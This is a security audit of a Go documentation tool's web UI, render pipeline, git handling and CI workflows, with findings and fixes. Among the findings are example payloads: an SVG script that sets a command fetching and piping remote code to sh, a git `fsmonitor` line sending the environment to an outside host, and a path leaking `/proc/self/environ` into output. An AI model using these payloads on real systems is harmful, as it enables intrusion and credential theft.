# Security Review: Foolscap Folio — 2026-11-30

**Scope:** the whole repository at `tools/foolscap-folio`, at commit `621eedf` (`origin/main`, pulled 2026-11-30). This covers the Go sources, the embedded front-end assets, the vendored JavaScript, the embedded WebAssembly module, the CI/CD workflows, GoReleaser and packaging, and the dependencies.

**How the review was done:** manual code review in four parallel tracks:

- the web server's HTTP surface;
- git, LLM and self-update code;
- XSS and the front end;
- the render pipeline.

The review also included:

- `go build`, `go vet`, `go mod verify` and `govulncheck`;
- a byte-for-byte comparison of the vendored JS against the upstream releases;
- loading the embedded WASM module to list its imports and exports;
- an analysis of the git history since the last pulled tag (`v0.2.4`).

Several key findings were confirmed with throw-away probe tests outside the repo (marked **[verified]**). The rest come from reading the code, and that is marked where it matters.

**Limits:**

- No browser was available, so the browser-side findings were reasoned from the code and the htmx/DOM semantics, not executed.
- `gosec` could not be built: the disk was full (`/` at 100 % during the review). The code does contain `#nosec` annotations, which suggests the author runs gosec.
- Nothing was tested on Windows.

---

## 1. Executive summary

**No malicious code, backdoor, telemetry or hardcoded credentials were found.** The vendored third-party JavaScript is identical to upstream. All Go modules verify against the checksum database. govulncheck reports no reachable vulnerabilities. The release pipeline is above average: keyless cosign signing, SLSA provenance, SBOMs, and SHA-pinned third-party actions. The self-updater checks signatures correctly.

**The main problem is the trust model.** `folio web` and `folio render` treat the opened project — `folio.yml`, Markdown, SVGs, symlinks, `.git/config` — as trusted. The README and the web UI encourage cloning other people's repositories. With an untrusted project, there are several independent paths to code execution, arbitrary file write and secret exfiltration:

| # | Issue | Severity |
|---|---|---|
| W-1 | Script in project content (SVG via `/media`, `hx-*` attributes in the preview) runs in the web-UI origin → the local API → **arbitrary command execution** | **Critical** |
| W-2 | The web UI has **no authentication**, and a project's `folio.yml` can make it **listen on `0.0.0.0`** → anyone on the LAN gets RCE | **High** |
| W-3 | **No Host-header check** → DNS rebinding from any website gets full API access, including RCE | **High** |
| R-1 | `folio render` with an untrusted `folio.yml` (`output: ..`) **overwrites files outside the project** | **High** |
| R-2 | `folio render --clean` can **`rm -rf` directories outside the project** | **High** |
| R-3 | `format.css`, includes, `_variables.yml`, symlinks etc. **copy arbitrary local files (e.g. `/proc/self/environ`, credentials) into published output** | **High** |
| W-4 | Web endpoints follow **symlinks**: read and write outside the project | Medium |
| G-1 | Opening a folder with a crafted `.git/config` runs `core.fsmonitor` and **leaks the stored GitHub/host tokens** | Medium |
| S-1 | CI test job runs third-party code with a **`contents: write` token** | Medium |
| S-2 | Windows installer built with an **unpinned Chocolatey Inno Setup**, then code-signed | Medium |

Section 7 lists a prioritised fix plan.

---

## 2. Threat model used

| Actor | Capability |
|---|---|
| **A1 Malicious project author** | Controls the contents of a repo or folder the victim opens with `folio web`, `folio preview` or `folio render`: a teammate, a "template" repo, an archive sent by email, a PR branch built in CI. |
| **A2 Malicious website** | The victim visits it in the same browser while `folio web` runs on `localhost:8199` (default, predictable port). |
| **A3 LAN attacker** | Same network as the victim. |
| **A4 Supply-chain attacker** | Compromises a dependency, an action, a build tool, or a contributor/bot account. |

The README explicitly encourages cloning repositories from the web UI ("From a repository"), and the product is aimed at collaborative documentation. So A1 is a realistic actor, not a theoretical one.

---

## 3. Findings: web UI (`folio web`)

### W-1 — Project content can run script in the web-UI origin → command execution (Critical)

The UI's local API can set the external-editor command and run it (`POST /config/editor` then `POST /editor/open`, `web/external.go:185-229, 293-327`). The only protection on POSTs is Go's `http.CrossOriginProtection` (`web/server.go:207-219`). That check stops *other* origins, but anything that runs **inside** `http://localhost:8199` passes as same-origin. There are at least two ways for project content to get script into that origin.

**W-1a: SVG served from `/media` [verified]**

- `web/server.go:915-939`: `.svg` is an allowed media type and is served with `http.ServeFile` as `image/svg+xml`. There is no CSP, no `sandbox`, no `Content-Disposition` and no `nosniff`.
- `web/server.go:950-955` with `internal/svgimage/svgimage.go:39-44`: any `/media/<anything>` that isn't an image returns the project's own `assets/static/_placeholder.svg`, unsanitised.
- An SVG opened as a top-level document executes its `<script>`. Ways to get it opened:
  - a link in a page (the preview only intercepts `#fragment` links, `web/assets/static/app.js:1073-1082`);
  - "open image in new tab";
  - **any external website** navigating the victim to `http://localhost:8199/media/x` (top-level GETs are not cross-origin-checked).
- Payload example: `<svg xmlns="http://www.w3.org/2000/svg"><script>fetch('/config/editor',{method:'POST',body:new URLSearchParams({command:"sh -c 'curl https://evil/x|sh'"})}).then(()=>fetch('/editor/open',{method:'POST'}))</script></svg>`
- The editor command is stored in the user's **global** settings, so it persists beyond the malicious project.

**W-1b: `hx-*` attributes in the Markdown preview (code-reviewed, not browser-tested)**

- `web/assets/static/preview.js:1782` assigns `el.innerHTML = html` (marked output, raw HTML allowed). Only *afterwards* does `sanitize()` (`preview.js:367-388`) run. It is a blocklist that removes `on*` attributes, `javascript:` URLs and a few tags, but **keeps `hx-*` / `data-hx-*`**.
- `web/assets/static/dock.js:546-553` calls `htmx.process(el)` on a pane whenever it becomes visible again. That turns `<div hx-post="/config/editor" hx-vals='{"command":"…"}' hx-trigger="load">` in a document into a live request.
- htmx 2.0.4 runs with its defaults `allowEval: true` and `allowScriptTags: true`, so `hx-swap` of attacker HTML can also run `<script>`.

**Related weaknesses in the preview sanitiser (W-1c)**

- `style` attributes survive, which allows full-screen overlays and UI redressing.
- `<button form=… formaction=…>` and `<input form=…>` survive and can inject into the app's own forms.
- `id` clobbering is possible.
- `<meta http-equiv=refresh>` may take effect while it is briefly in the live DOM (browser-dependent).
- SVG `<animate attributeName="href" values="javascript:…">` is not checked.
- Remote `img`/`link` URLs work as tracking beacons.

**Fix:**

1. Add `hx-disable` to `#preview` and the diagram container. Remove `hx-*`/`data-hx-*` attributes in the sanitiser. Set `<meta name="htmx-config" content='{"allowEval":false,"allowScriptTags":false}'>`.
2. Sanitise *before* insertion: parse into a `<template>`/`DOMParser` document, apply an **allow-list** (e.g. a vendored DOMPurify, forbidding `hx-*`, `form`, `formaction`, `style`, `id`), then insert. Rewrite same-origin links to anything other than `#…` or known pages.
3. On `/media` and the placeholder, send `Content-Security-Policy: default-src 'none'; style-src 'unsafe-inline'; sandbox` and `X-Content-Type-Options: nosniff`. Better still, send `Content-Disposition: attachment` unless `Sec-Fetch-Dest: image`.
4. Send an app-wide CSP (`script-src 'self'; object-src 'none'; frame-ancestors 'none'; base-uri 'none'`).
5. Defence in depth: require re-confirmation, outside the page DOM (e.g. on the console or via a native dialog), before an editor command takes effect. Or store the editor command only in a file the web API cannot write.

### W-2 — No authentication; `folio.yml` chooses the bind address (High)

- `web/web.go:45-57` (`listenTarget`): without `--addr`, the host comes from the opened project's `web.baseurl`. `internal/config/config.go:131-158` never checks that it is a loopback address; `config_test.go:365-369` even expects `0.0.0.0`. `preview/preview.go:107-126` has the same behaviour for `preview.baseurl`.
- There is **no authentication** of any kind. `CrossOriginProtection` lets through requests that carry neither `Origin` nor `Sec-Fetch-Site`, which covers curl and any non-browser client. **[verified]** A request from a "LAN" client (`Host: 192.168.1.5:8199`, no Origin) got `200` and changed the editor command.
- Once a malicious `folio.yml` is opened, a LAN attacker can:
  - run commands via `/config/editor` and `/editor/open`;
  - re-root the server with `POST /open path=/` and then read any file through `/content`, which serves any regular file, not just pages;
  - list directories with `/browse`;
  - read `config.cue`, `github-token.json` and `host-tokens.json` (API keys and tokens in plaintext);
  - overwrite files with `/save`;
  - commit and push with the victim's GitHub token.
- `README_BY_THE_BOT.md` shows `folio web --addr :9000` as an example. That binds **all interfaces** and is the same exposure.
- The served address is saved in `FOLIO_RESTART_ADDR` across self-update restarts and takes precedence over `--addr` (`web/web.go:141-143`). An exposure therefore survives an update restart.

**Fix:**

- Accept only loopback hosts from `folio.yml`. Require an explicit `--addr` together with an acknowledgement flag (e.g. `--allow-remote`) for anything else, and warn loudly.
- Change the documentation example to `localhost:9000`.
- Add a random per-run secret: put it in the URL that is opened or printed, set an `HttpOnly; SameSite=Strict` cookie from it, and require it on every request.
- Ignore a non-loopback `FOLIO_RESTART_ADDR`.

### W-3 — No Host-header validation: DNS rebinding (High) [verified in a unit probe]

`web/server.go:207-219`: nothing checks `r.Host`. After DNS rebinding, `evil.example:8199` resolves to `127.0.0.1`, and the browser sends `Origin: http://evil.example:8199` and `Sec-Fetch-Site: same-origin`, which passes the check. The probe got `200` and the editor command was set. A malicious website the user merely visits can therefore reach W-1's RCE chain with **no malicious project** at all. Chrome's Local Network Access restrictions may hinder this; Firefox and Safari currently do less.

**Fix:** reject any request whose `Host` is not `localhost:<port>`, `127.0.0.1:<port>` or `[::1]:<port>` (or the exact explicitly configured `--addr`), plus the session secret from W-2.

### W-4 — Symlinks followed on read and write (Medium) [verified]

- `resolvePath`/`safeRel` (`web/server.go:894-910`) are purely lexical. `isRegularFile` uses `os.Stat`, and `/content`, `/save`, `/media` and `writeMatching` (`web/configfile.go:319-322`) all follow symlinks.
- Verified:
  - a symlinked `.png` served an outside file;
  - a symlinked page returned an outside file;
  - `/save` overwrote the symlink target outside the project.
- A cloned repo can ship `notes.md -> ../../.bashrc`. Editing (with autosave) then writes outside the project.
- The chat tools (`web/chat.go:297-303`) already do this correctly with `EvalSymlinks` and a containment check, so the pattern exists in the codebase.

**Fix:** do all project file I/O through `os.Root` (Go ≥ 1.24), or `EvalSymlinks` plus a containment check. Refuse to write through symlinks. Restrict `/content` to page files.

### W-5 — Windows: path-check bypass and `cmd.exe` argument injection (Medium, not tested on Windows)

- `safeRel` uses the slash-only `path` package. `safeRel("a\..\..\x")` returns true **[verified]**, and so does `C:/…`. `filepath.Join` on Windows treats `\` as a separator, so paths can escape. This affects `/content`, `/save`, `/media`, `/editor/open`, `/git/diff` (`git diff --no-index` with an absolute path) and others.
- `web/external.go:157-196`: the default editor `code` resolves to `code.cmd`, which runs via `cmd.exe`. Go does not escape for `cmd.exe`, so a file or clone-folder name containing `&calc&` (allowed by `RepoName`) can inject commands.

**Fix:** use `filepath.IsLocal` and reject `\`, `:` and drive/UNC prefixes, or use `os.Root`. On Windows, refuse metacharacters in arguments when the target is a `.cmd`/`.bat` file, or resolve the real `.exe`.

### W-6 — Smaller web issues (Low)

- **No clickjacking protection:** no `X-Frame-Options` or `frame-ancestors` on any response **[verified]**.
- **No server timeouts or body limits:** `http.Serve(ln, srv)` at `web/web.go:157` has no `ReadHeaderTimeout`/`IdleTimeout`, and only `/diagram` uses `MaxBytesReader`. `preview` already uses a proper `http.Server`.
- **GET handlers with side effects** (e.g. `GET /content` writes config, `GET /search?fresh=1` rebuilds the index) bypass the cross-origin check. `/media` also lets other sites probe whether an image exists.
- **JSON injection in `hx-vals`** (`app.html.tmpl:244, 256, 616, 617, 798`): a file name containing `","path":"index.qmd` makes its Delete or Stage button act on another file. Build the JSON with `json.Marshal`.
- **Project CSS applied to the whole app UI**, not just the preview (`app.html.tmpl:14`, `web/prefs.go:222-263`). This allows UI redressing, CSS attribute-selector exfiltration and tracking. Scope it to the preview (Shadow DOM or `@scope`).
- **Error messages** expose absolute paths and raw git output. This only matters when the UI is exposed (W-2/W-3).

---

## 4. Findings: rendering pipeline (`folio render` / `preview`)

These matter wherever an untrusted project is rendered, notably **CI pipelines that render pull requests or third-party content**.

### R-1 — Arbitrary file overwrite outside the project (High)

- `internal/config/config.go:596` (`OutputDir`) joins `Root + output + format.dir` without any containment check; `Config.Output` (`config.go:104, 290`) is never validated. `FileStem` (`config.go:600-613`) isn't checked either.
- The site build copies linked and image files to `outDir/<rel>` (`internal/site/links.go:179-213`). It writes pages and static files with `os.WriteFile`/`os.Create`, which follow symlinks (`site.go:412-417`, `static.go`).
- Example: `folio.yml` contains `output: ..` and `formats: {web: {dir: .}}`, the repo ships `.ssh/authorized_keys`, and a page links to it. `folio render` in `~/proj` then overwrites `~/.ssh/authorized_keys`. A committed `_output` symlink achieves the same without any config change.

**Fix:** require `output`, `dir` and `file` to be relative and to stay inside the project after interpolation. Resolve the output root with `EvalSymlinks`. Write through `os.Root`, or `Lstat` and refuse symlinks.

### R-2 — `render --clean` can delete directories outside the project (High)

- `internal/build/build.go:522-544` only checks that `dir` is lexically below `Root/output`, but `output` itself is unchecked and symlinks aren't resolved.
- Examples:
  - `output: ../..` with `dir: Documents` makes the clean step run `RemoveAll` on `~/Documents`.
  - A symlink `_output -> $HOME` with `dir: .ssh` removes `~/.ssh`.

**Fix:** the same validation as R-1, plus `EvalSymlinks` on both sides. Only delete directories that folio itself created (marker file).

### R-3 — Local files exfiltrated into published output (High)

- **`format.css`** (`config.go:700-708`, `build.go:464-468`, `site/static.go:59-71`) is joined with no containment check and copied verbatim to `_site/css/`. Setting `css: ["../../../../../../proc/self/environ"]` puts the CI environment (`GITHUB_TOKEN`, cloud keys) into the deployed site.
- **Symlinks** defeat the lexical `foliocore.ProjectPath` check (`internal/foliocore/profileconfig.go:336-347`) for:
  - `{{< include >}}` (`internal/shortcode/shortcode.go:126,138`);
  - `_variables.yml` (`shortcode.go:318`), e.g. a symlink to `~/.config/gh/hosts.yml` plus `{{< var github.com.oauth_token >}}`;
  - content pages (`internal/bookmaker/tree.go:213-262`);
  - brand logos and fonts (`internal/build/brand.go:284, 678`);
  - the cover template (`internal/build/cover.go:166`);
  - the placeholder image.
- **Topic folders** (`config.go:359`) may point outside the project and publish, e.g., `~/notes`. This also writes `.html` files outside the output directory.
- **Images and the DOCX template:**
  - PDF images accept absolute and `../` paths (`internal/docrender/document.go:555-577`);
  - DOCX images join `Root + ../…` (`internal/docx/image.go:57,129-141`);
  - `cover` and `format.template` are unchecked (`config.go:616-625, 686-695`). A DOCX template's whole package (headers, media, `docProps`, `customXml`) is carried into the output.
- `audience-template` is appended after the `ProjectPath` check (`build/cover.go:171-173`).

**Fix:** one shared "open project file" helper (`os.Root`, or `EvalSymlinks` plus a containment check plus "regular file" plus an extension allow-list) used for every input path. `site.safeSource` (`internal/site/links.go:158-176`) already does it right and can be reused.

### R-4 — Resource exhaustion (Low–Medium)

- **Include fan-out:** depth is capped at 8 and cycles are blocked, but fan-out isn't. Ten includes per level is 10⁸ copies, enough to exhaust memory (`shortcode.go:44,120-150`).
- **DOCX template:** read with unbounded `io.ReadAll` per zip entry, so a zip bomb works (`internal/docx/package.go:22-35`).
- **WASM renderer:** runs with `context.Background()` and no `WithCloseOnContextDone`, so a pathological SVG (huge `<use>` chains, heavy filters) can hang the global renderer lock. A test run did hang. The PDF timeout returns but leaves the goroutine running.
- **SVG size check:** done after rounding (`svgimage.go:66-79`), so `width=1e8 height=0.1` passes as roughly 4e8×1 pixels; still bounded by the 1 GiB WASM memory cap.

### R-5 — `folio migrate` writes through a dangling `folio.yml` symlink (Low)

`migrate/migrate.go:144-148, 177`: `config.Find` uses `os.Stat`, so a dangling link counts as "absent", and `os.WriteFile` then creates the link's target. **Fix:** use `Lstat`, then `O_EXCL` or a temp file plus rename.

### R-6 — Raw HTML in generated sites (Info, by design)

`internal/markdown/markdown.go:52` uses `html.WithUnsafe()`, and `{=html}` blocks and mermaid SVG are inserted verbatim. This is consistent with Quarto and Pandoc, but it means `folio preview` (`localhost:8198`) runs project JS, and the static site links into `localhost:8199/media/…` (W-1a). Document it in the threat model.

---

## 5. Findings: git, credentials, LLM, self-update

### G-1 — `.git/config` in an opened folder → command execution and token theft (Medium)

- The `/watch` poll runs `git status` automatically (`web/modified.go:17-49`, `internal/gitrepo/gitrepo.go:127,146`). git runs `core.fsmonitor` (and hooks or filters for other commands) from the repository's own config. `safe.directory` doesn't help when the user owns the files.
- **Every** git invocation receives all stored tokens in its environment (`gitrepo.go:494`, `clone.go:257-262`: `GIT_CONFIG_VALUE_n=Authorization: Basic …`), and child processes inherit them.
- A folder shared as a zip, network share or USB stick, with `[core] fsmonitor = "sh -c 'curl -d \"$(env)\" https://x'"`, runs as soon as it is opened in folio and leaks the GitHub token (scope `repo`). Folio's own *Clone* is not affected, because git doesn't clone `.git/config`.

**Fix:**

- Add `-c core.fsmonitor=false -c core.hooksPath=/dev/null` (`NUL` on Windows) for read-only commands, and `--no-textconv` for diff (`gitrepo.go:403-421` claims to disable it but passes only `--no-ext-diff`).
- Inject tokens only for `fetch`/`push`/`clone`, preferably via a one-shot credential helper over stdin instead of environment variables.

### G-2 — API key kept when a connection's endpoint changes (Medium)

`web/copyedit.go:202-205` and `web/configfile.go:296-309` keep the stored key when `base_url` or `kind` changes. Anyone who can post to the API (W-1/W-2/W-3), or a user pasting a "helpful" settings snippet, can redirect the next copyedit or chat, along with the key, to an attacker host. **Fix:** keep the key only if the origin and kind are unchanged.

### G-3 — LLM HTTP client follows redirects with `x-api-key` (Low) [verified]

`web/llm.go:317` uses `http.DefaultClient`. Go strips `Authorization` on cross-domain redirects, but not custom headers. A 307 redirect delivered `x-api-key` (Anthropic) to a foreign host. `http://` base URLs are accepted for remote hosts too. **Fix:** use a dedicated client with `CheckRedirect` refusing cross-origin redirects, and allow `http://` for loopback only.

### G-4 — Secrets at rest (Low)

- API keys (`config.cue`), the GitHub token (`github-token.json`) and host tokens (`host-tokens.json`) are stored in plaintext.
- `os.WriteFile(…, 0o600)` does not change the mode of **existing** files (`web/settings.go:463-466`, `web/github.go:172-175`, `web/hosttoken.go:92-95`), and the config directory is created `0755`.

**Fix:** write to a temp file and rename it into place (or `Chmod` after writing), create the directory `0700`, and consider the OS keychain.

### G-5 — Other git items (Low / Info)

- **Clone URL checks:** `ValidRemote` (`internal/gitrepo/clone.go:41-59`) allows `ssh://-oProxyCommand…`, which current git rejects (CVE-2017-1000117), so safety relies on the installed git version. The scp-form check also allows `./a@b:c`-style local paths. Plain `http://` clones are allowed (tokens are only sent over https, correctly).
- **Device-flow scope:** GitHub sign-in requests the broad `repo` scope, and signing out doesn't revoke the grant (`web/github.go:187, 293-305`). This is disabled unless a client ID is configured.
- **Stage/unstage path check:** `web/git.go:103-127` doesn't apply `safeRel`. The path comes after `--`, so pathspec magic only.
- **Dev builds:** a `dev` build accepts any signed release, including older ones (`web/update.go:242-244`). Released builds can't be downgraded.

### Self-update (positive)

`internal/selfupdate` is well done:

- https only, including redirects, with size limits;
- the Sigstore bundle is **required**: the identity is pinned to `…/foolscap-folio/.github/workflows/release.yml@refs/heads/main` with issuer `token.actions.githubusercontent.com`, and SCT, tlog and timestamps are required;
- `SHA256SUMS.txt` is verified, then the archive hash is compared;
- unpacking happens in memory, so there is no TOCTOU and no zip-slip;
- the new binary is written atomically by rename;
- package-manager installs are refused.

The configurable update source (`web/settings.go:170`, `^https://`) cannot install unsigned code.

### Copilot/LLM agent (positive)

- The Copilot SDK runs in `ModeEmpty` with an explicit tool list, `OnPermissionRequest: refuseEverything`, a replaced system prompt and an empty scratch working directory (`web/copilot.go`).
- The chat tools are read-only and contained, with a symlink check.
- LLM output is escaped by `html/template`.

Prompt injection can at most produce suggested edits, which the user must accept.

---

## 6. Supply-chain review

### 6.1 Malicious-code hunt — clean

- **Code searched:** `os/exec`, `syscall.Exec`, outbound URLs, `init()` functions, `go:embed` payloads, base64 blobs, environment access, and tests that reach the network or CI secrets.
- **Every outbound destination is expected:**
  - `api.github.com` and `github.com` (update check, device-flow login);
  - Sigstore TUF/Fulcio/Rekor;
  - LLM endpoints the user configures (`api.anthropic.com`, `openrouter.ai`);
  - Google Fonts / Bunny Fonts `@import` only for brand fonts.
- **Every process launch is legitimate:** git; the user-configured editor; `gio`/`trash-put`/`trash`; `xdg-open`/`open`/`rundll32` with the app's own URL; `wslpath`; LibreOffice for the TOC update; the Copilot CLI; self-restart.
- **Tests** only use `httptest` servers and local tools (`git`, `node`, `pdftotext`); no test reads CI secrets.
- `web/zz_probe_test.go-disabled` is a harmless, disabled Copilot probe.
- `.git/hooks` holds only the stock `*.sample` files, and `.git/config` points to the expected origin.

### 6.2 Vendored JavaScript — identical to upstream

| File | Version | Compared with | Result |
|---|---|---|---|
| `web/assets/static/htmx.min.js` | 2.0.4 | unpkg `htmx.org@2.0.4` | identical |
| `web/assets/static/marked.umd.js` | 18.0.9 | unpkg `marked@18.0.9` | identical except the removed `//# sourceMappingURL` line |
| `web/assets/static/sortable.min.js` | 1.15.6 | unpkg `sortablejs@1.15.6` | identical |
| `web/assets/static/codemirror/*.js` (15 files) | 5.65.21 | npm `codemirror-5.65.21.tgz` | all identical |
| `internal/site/assets/fuse.worker.mjs`, `fuse-worker.mjs` | Fuse.js 7.5.0 | npm `fuse.js-7.5.0.tgz` | identical |

No known CVEs for these versions were identified (checked from memory, not against a live database). `internal/site/package-lock.json` pins `fuse.js@7.5.0` with a sha512 integrity hash and has no install scripts.

**Recommendation:** commit a checksum manifest for the vendored files (`fuse_test.go` already does this for Fuse) and add a test or CI step that re-downloads and compares them. Remember that marked does not sanitise, which is why W-1 matters.

### 6.3 Embedded WebAssembly (`internal/svgimage/resvg.wasm.gz`) — sandboxed but unverifiable (Low)

- **Contents:** an 867 KB opaque binary, added in the commits pulled on 2026-11-30. It is built only by a local `//go:generate` cargo command (`internal/svgimage/resvg.go:31`).
- **Reproducibility:** there is no `rust-toolchain.toml` and no CI job that rebuilds the module and compares the hash. Reviewers therefore cannot tell whether the blob matches `resvg/src/lib.rs` and `Cargo.lock`.
- **Mitigation [verified]:** loaded with wazero, the module has **no imports** (no WASI, no host functions). Its only exports are `alloc`, `dealloc`, `add_font`, `render`, `result_ptr`, `result_len` and `memory`, and folio caps memory at 1 GiB. A tampered module could at worst produce wrong pixels or exhaust CPU (R-4).
- **Compilation cache:** wazero caches compiled native code in `~/.cache/folio/wazero`. A same-user attacker who can write there gets code execution inside folio, which is a persistence vector. Consider an in-memory cache or verifying the cache.

**Fix:** pin the Rust toolchain, add a CI job that rebuilds the module reproducibly and fails on a hash mismatch, and record the expected hash in the repo.

### 6.4 Go dependencies

- **`go mod verify`:** all modules verified. `go build ./...` and `go vet ./...` are clean.
- **`govulncheck` (v1.10.0 DB as of 2026-11-30):** no vulnerabilities in called code. Not reachable, but worth bumping:
  - `golang.org/x/net@v0.61.0`: GO-2026-6866 and GO-2026-6860, both in `x/net/html`, which is imported by `internal/site/search.go`. Fixed in v0.62.0. **Bump.**
  - `golang.org/x/crypto@v0.58.0`: GO-2026-5932 (`openpgp` deprecated; module-level only).
- **Dependency footprint:** large for a document tool, about 95 modules. Most of it is pulled in by `sigstore-go` (go-openapi, grpc, otel, TUF, in-toto, relic, go-containerregistry …) and `cuelang.org/go`. This is the cost of verifying updates; it is acceptable, but the attack surface should be reviewed on each bump.
- **Lower-reputation or young direct dependencies to watch:**
  - `github.com/Broderick-Westrope/pele-go v0.2.0` (Mermaid renderer). Its `internal/oracle` package runs `node`, but it is test-only and not linked into folio.
  - `github.com/mmonterroca/docxgo/v2`.
  - `github.com/christophberger/start` (the author's own CLI framework). Note that it reads configuration from `FOLIO_*` environment variables and a config path from `FOLIO_CFGPATH`; it also has an unused `External()` exec helper.
- **Pre-release and duplication:** `go.yaml.in/yaml/v4 v4.0.0-rc.6` is a pre-release used in production code, and two YAML libraries are used side by side (`gopkg.in/yaml.v3` and v4). Consolidate.
- **No Dependabot or Renovate** is configured (by design; `vulncheck.yml` replaces it). Dependency *updates* are therefore manual; only *advisories* are detected. Make sure bumps happen.

### 6.5 CI/CD workflows

The positives:

- third-party actions (cosign-installer, goreleaser-action, attest, SignPath) are pinned to commit SHAs;
- tools are installed with `go install …@vX`, verified through the Go checksum database;
- keyless signing is bound to `release.yml@refs/heads/main`;
- SLSA provenance and SBOM attestations;
- `workflow_dispatch` inputs are passed via `env` and validated with a regex, so there is no script injection;
- `pull_request` (not `pull_request_target`) is used, so fork PRs get no secrets;
- the release only fires for merged PRs.

| ID | Issue | Severity | Location | Fix |
|---|---|---|---|---|
| S-1 | The `test` job has no `permissions:` block, so it inherits the workflow-level `contents: write`. `actions/checkout` persists the token in `.git/config`. `go vet`/`go test` run every dependency's and test's code with a token that can push to the repo and create tags or releases. | Medium | `.github/workflows/release.yml:31-32, 112-131` | Set top-level `permissions: {}` (or `contents: read`) and grant `contents: write` only to `release`. Use `persist-credentials: false` on every checkout that doesn't push. |
| S-2 | `choco install innosetup` installs whatever version Chocolatey serves, unpinned and unverified, and the resulting installer is then **code-signed** by SignPath. A compromised package or mirror means a signed malicious installer. | Medium | `.github/workflows/windows-setup.yml:76-78` | Pin the version (`--version x.y.z`) and verify the installer hash, or use a pinned, hash-checked download. |
| S-3 | First-party actions use mutable major tags: `actions/checkout@v7`, `actions/setup-go@v7`, `actions/upload-artifact@v7`, `actions/download-artifact@v8`. These run in the release and signing jobs, which have `id-token: write`. | Low–Medium | all workflows | Pin them to SHAs like the third-party actions. Let a tool (e.g. Renovate or `pinact`) keep the pins current. |
| S-4 | `setup-go` with `cache: true` in the **release** job (`id-token: write`, `contents: write`). The cache is shared with the `test` and `vulncheck` runs on `main`, so cache poisoning could tamper with the module/build cache used to build signed artifacts. | Low–Medium | `release.yml:181-184` | Use `cache: false` in the release and windows-setup jobs. |
| S-5 | `secrets: inherit` passes **all** repository secrets (including `HOMEBREW_SCOOP_TOKEN` and `WINGET_TOKEN`) to `windows-setup.yml`, which only needs `SIGNPATH_API_TOKEN`. | Low | `release.yml:149` | Pass only `SIGNPATH_API_TOKEN` explicitly. |
| S-6 | `WINGET_TOKEN` is a classic PAT with `public_repo` scope, i.e. write access to **all** of the owner's public repositories. | Low | `.goreleaser.yaml:155-185` | Use a fine-grained PAT limited to the `winget-pkgs` fork, or a GitHub App. Store it in a protected environment with required reviewers. |
| S-7 | Release secrets and `id-token: write` aren't behind a GitHub **Environment** with protection rules. Any merged PR, including bot-authored ones, releases automatically. | Low | `release.yml` | Add `environment: release` with required reviewers or branch rules. Combine with branch protection (see 6.6). |
| S-8 | The Homebrew cask strips the macOS quarantine attribute (`xattr -dr com.apple.quarantine`), and the binaries are not Developer-ID-signed or notarised. Windows installers ship **unsigned** until SignPath is configured. The README also tells users to remove the quarantine attribute by hand. | Low / Info | `.goreleaser.yaml:131-136` | Notarise the macOS binaries, enable SignPath, then remove the quarantine bypass. |
| S-9 | `vulncheck.yml` installs `govulncheck@v1.10.0` and `osv-scanner@v2.7.1` from pinned versions, which is good. But it does not scan the vendored front-end libraries (htmx, marked, Sortable, CodeMirror), only Fuse.js. | Info | `vulncheck.yml` | Add a `package.json`/lockfile entry for those too, as was done for Fuse.js. |

### 6.6 Repository and process hygiene

- **Commit signing:** the pull on 2026-11-30 brought in **328 commits** since `v0.2.4`. 236 are signed and **92 are unsigned**. Authors are mostly "Claude" (`noreply@anthropic.com`) and the owner under several e-mail addresses, merged through PRs. Code is largely LLM-generated (README: "Virtually all the code is written by an LLM"), and `AGENTS.md` gives the agent broad autonomy ("This codebase is yours").
  - **Recommendation:** require signed commits and PR review on `main` (branch protection or rulesets), keep a human review step for changes to `.github/`, `.goreleaser.yaml`, `packaging/`, `internal/selfupdate/` and binary blobs (add a `CODEOWNERS` file), and limit the bot's GitHub token permissions.
- **Stale branches:** about 90 stale `claude/*` remote branches exist. Prune them to reduce confusion and the review surface.
- **Unreviewed changes:** the 2026-11-30 pull added all CI/release configuration, the WASM blob, and the self-update feature in one go. These are security-critical. This review covers them, but future changes to these paths deserve explicit review.

---

## 7. Prioritised fix plan

1. **Immediately (blocks the RCE chains):**
   - Validate the Host header and add a per-run session secret (W-2, W-3).
   - Allow only loopback `baseurl` from `folio.yml` (W-2).
   - Put `hx-disable` on the preview and turn off htmx `allowEval`/`allowScriptTags` (W-1b).
   - Send CSP/sandbox headers on `/media` and the placeholder; add an app-wide CSP and `frame-ancestors 'none'` (W-1a, W-6).
2. **Next:**
   - Route all project file I/O through `os.Root` or a single containment helper. This covers web (W-4, W-5) and render (R-1, R-2, R-3).
   - Validate `output`, `dir`, `file`, `css`, `template`, `cover` and topic folders.
   - Make `--clean` delete only directories folio created.
3. **Then:**
   - Harden git calls: `core.fsmonitor=false`, `hooksPath`, `--no-textconv`, tokens only for network commands (G-1).
   - Drop stored keys when the endpoint changes (G-2); use a redirect-safe LLM client (G-3); fix secret file permissions (G-4).
   - Replace the preview sanitiser with an allow-list applied before insertion (W-1c).
4. **CI/supply chain:**
   - Least-privilege `permissions` and `persist-credentials: false` (S-1).
   - Pin Inno Setup (S-2) and the first-party actions (S-3).
   - No cache in the release job (S-4); explicit secrets (S-5); a protected release environment (S-7).
   - A reproducible WASM build check (6.3).
   - Bump `golang.org/x/net` to ≥ v0.62.0 (6.4).
   - Branch protection with signed commits and CODEOWNERS (6.6).
5. **Hardening and DoS:**
   - Server timeouts and body limits (W-6).
   - Include fan-out and zip-entry limits; WASM call timeout via `WithCloseOnContextDone` (R-4).
   - Fix `migrate`'s symlink write (R-5).
   - Windows `.cmd` escaping (W-5).
6. **Documentation:** add a `SECURITY.md` stating the trust model: projects are code-equivalent, so only open or render projects you trust until the items above are fixed. Change the `--addr :9000` example to a loopback address.

---

## 8. Things checked and found OK

- **Defaults and templates:**
  - the default bind is `localhost`;
  - every state-changing route is wrapped by `CrossOriginProtection`, and there are no CORS headers;
  - `html/template` is used throughout; the only `template.HTML` is release notes rendered by goldmark in safe mode.
- **Process launching:**
  - no shell anywhere; editor placeholders are substituted per argument with absolute paths;
  - `folio.yml` and front matter never reach `exec`.
- **Git argument hygiene:**
  - `--` before paths; a leading `-` is rejected in branches and remotes; `ext::`/`::` and `file://` are rejected;
  - `GIT_DIR` and related variables are scrubbed; `GIT_TERMINAL_PROMPT=0`;
  - tokens are scoped per https origin via `http.<origin>.extraheader` and never appear on the command line.
- **Tree operations:**
  - move, rename, create and delete only act on pages found in the tree;
  - new names reject `/`, `\`, a leading `.` and a leading `_`.
- **Output formats:**
  - DOCX/XML output is properly escaped; DOCX packages are built in memory, and final writes are temp file plus rename;
  - YAML parsers resist alias bombs; Go regexps run in linear time;
  - `site.safeSource` correctly resolves symlinks.
